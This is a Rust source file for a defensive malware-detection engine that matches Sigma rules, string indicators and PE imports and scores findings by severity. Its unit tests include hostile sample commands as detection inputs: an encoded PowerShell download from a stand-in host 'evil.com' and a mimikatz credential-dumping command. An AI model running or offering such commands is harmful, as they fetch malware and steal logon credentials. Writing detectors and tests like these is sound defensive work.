//! Behavioral rule evaluator engine

use tracing::{debug, trace};

use crate::behavior::default_rules::DefaultRuleSet;
use crate::behavior::indicators::IndicatorScanner;
use crate::behavior::pe_analyzer::PeBehaviorAnalyzer;
use crate::behavior::sigma::SigmaRule;
use crate::behavior::types::{BehaviorFinding, MitreTechnique, Severity};

/// Behavioral detection engine
pub struct BehavioralEngine {
    rules: Vec<SigmaRule>,
    indicator_scanner: IndicatorScanner,
    pe_analyzer: PeBehaviorAnalyzer,
}

impl BehavioralEngine {
    pub fn new() -> Self {
        Self {
            rules: DefaultRuleSet::rules(),
            indicator_scanner: IndicatorScanner::new(),
            pe_analyzer: PeBehaviorAnalyzer::new(),
        }
    }

    /// Add custom Sigma rules
    pub fn add_rule(&mut self, rule: SigmaRule) {
        self.rules.push(rule);
    }

    /// Add rules from text (YAML format)
    pub fn add_rules_from_text(&mut self, text: &str) {
        for rule in crate::behavior::sigma::parse_rules(text)
            .into_iter()
            .flatten()
        {
            self.rules.push(rule);
        }
    }

    /// Analyze file content for behavioral indicators
    pub fn analyze(&self, content: &str) -> Vec<BehaviorFinding> {
        let mut findings = Vec::new();
        debug!(content_len = content.len(), "Running behavioral analysis");

        // 1. Evaluate Sigma rules
        for rule in &self.rules {
            if rule.matches(content) {
                trace!(rule_id = %rule.id, rule_title = %rule.title, "Sigma rule matched");
                let matches = rule.evaluate(content);
                let severity = match rule.level {
                    crate::behavior::sigma::SigmaLevel::Low => Severity::Low,
                    crate::behavior::sigma::SigmaLevel::Medium => Severity::Medium,
                    crate::behavior::sigma::SigmaLevel::High => Severity::High,
                    crate::behavior::sigma::SigmaLevel::Critical => Severity::Critical,
                };

                let technique = MitreTechnique::new(&rule.technique, &rule.title, &rule.tactic);

                let mut finding = BehaviorFinding::new(
                    &rule.description,
                    severity,
                    &format!("sigma:{}", rule.id),
                )
                .with_technique(technique)
                .with_confidence(match severity {
                    Severity::Critical => 90,
                    Severity::High => 80,
                    Severity::Medium => 60,
                    Severity::Low => 40,
                    _ => 30,
                });

                for m in matches {
                    finding = finding.with_evidence(&m);
                }

                findings.push(finding);
            }
        }

        // 2. Scan for string indicators
        let indicator_findings = self.indicator_scanner.scan(content);
        for mut f in indicator_findings {
            f.source = "indicator".into();
            findings.push(f);
        }

        // 3. Analyze PE imports
        let pe_findings = self.pe_analyzer.analyze(content);
        for mut f in pe_findings {
            f.source = "pe_import".into();
            findings.push(f);
        }

        // Deduplicate by description
        findings.sort_by_key(|f| std::cmp::Reverse(f.risk_score()));
        findings.dedup_by(|a, b| a.description == b.description);

        debug!(
            finding_count = findings.len(),
            "Behavioral analysis complete"
        );
        findings
    }

    /// Get a summary of findings
    pub fn summarize(&self, findings: &[BehaviorFinding]) -> BehavioralSummary {
        let mut summary = BehavioralSummary::default();
        for f in findings {
            summary.total_findings += 1;
            summary.max_risk = summary.max_risk.max(f.risk_score());
            summary.total_risk += f.risk_score() as u32;

            match f.severity {
                Severity::Critical => summary.critical += 1,
                Severity::High => summary.high += 1,
                Severity::Medium => summary.medium += 1,
                Severity::Low => summary.low += 1,
                Severity::Info => summary.info += 1,
            }

            for t in &f.techniques {
                summary
                    .techniques
                    .entry(t.id.clone())
                    .or_insert_with(|| t.clone());
            }
        }

        if summary.total_findings > 0 {
            summary.avg_risk = summary.total_risk / summary.total_findings as u32;
        }

        summary
    }

    /// Number of loaded rules
    pub fn rule_count(&self) -> usize {
        self.rules.len()
    }
}

impl Default for BehavioralEngine {
    fn default() -> Self {
        Self::new()
    }
}

/// Summary of behavioral analysis
#[derive(Debug, Clone, Default)]
pub struct BehavioralSummary {
    pub total_findings: usize,
    pub critical: usize,
    pub high: usize,
    pub medium: usize,
    pub low: usize,
    pub info: usize,
    pub max_risk: u8,
    pub avg_risk: u32,
    pub total_risk: u32,
    pub techniques: std::collections::HashMap<String, MitreTechnique>,
}

impl BehavioralSummary {
    pub fn is_suspicious(&self) -> bool {
        self.critical > 0 || self.high > 0 || self.max_risk >= 60
    }

    pub fn threat_level(&self) -> &'static str {
        if self.critical > 0 {
            "CRITICAL"
        } else if self.high > 0 {
            "HIGH"
        } else if self.medium > 0 {
            "MEDIUM"
        } else if self.low > 0 {
            "LOW"
        } else {
            "CLEAN"
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_engine_has_default_rules() {
        let engine = BehavioralEngine::new();
        assert!(engine.rule_count() >= 10);
    }

    #[test]
    fn test_engine_detects_powershell() {
        let engine = BehavioralEngine::new();
        let content =
            "powershell -EncodedCommand SQBFAFgA (Invoke-WebRequest http://evil.com/malware.exe)";
        let findings = engine.analyze(content);
        assert!(!findings.is_empty());
        assert!(findings.iter().any(|f| f.severity == Severity::Critical));
    }

    #[test]
    fn test_engine_detects_mimikatz() {
        let engine = BehavioralEngine::new();
        let content = "mimikatz.exe sekurlsa::logonpasswords";
        let findings = engine.analyze(content);
        assert!(!findings.is_empty());
    }

    #[test]
    fn test_engine_clean_content() {
        let engine = BehavioralEngine::new();
        let content = "This is a normal text file with no suspicious content at all.";
        let findings = engine.analyze(content);
        assert!(findings.is_empty());
    }

    #[test]
    fn test_engine_summary() {
        let engine = BehavioralEngine::new();
        let content = "powershell -EncodedCommand Invoke-WebRequest certutil -urlcache mimikatz";
        let findings = engine.analyze(content);
        let summary = engine.summarize(&findings);

        assert!(summary.total_findings > 0);
        assert!(summary.is_suspicious());
        assert!(!summary.techniques.is_empty());
    }

    #[test]
    fn test_add_custom_rule() {
        let mut engine = BehavioralEngine::new();
        let initial_count = engine.rule_count();

        let rule = SigmaRule::parse(
            r#"
title: Custom Test Rule
id: custom-001
level: medium
description: Test custom rule
tactic: execution
technique: T1059
detection:
  strings:
    - "CUSTOM_MARKER_12345"
  condition: any
"#,
        )
        .unwrap();

        engine.add_rule(rule);
        assert_eq!(engine.rule_count(), initial_count + 1);

        let findings = engine.analyze("some content with CUSTOM_MARKER_12345 in it");
        assert!(!findings.is_empty());
    }
}
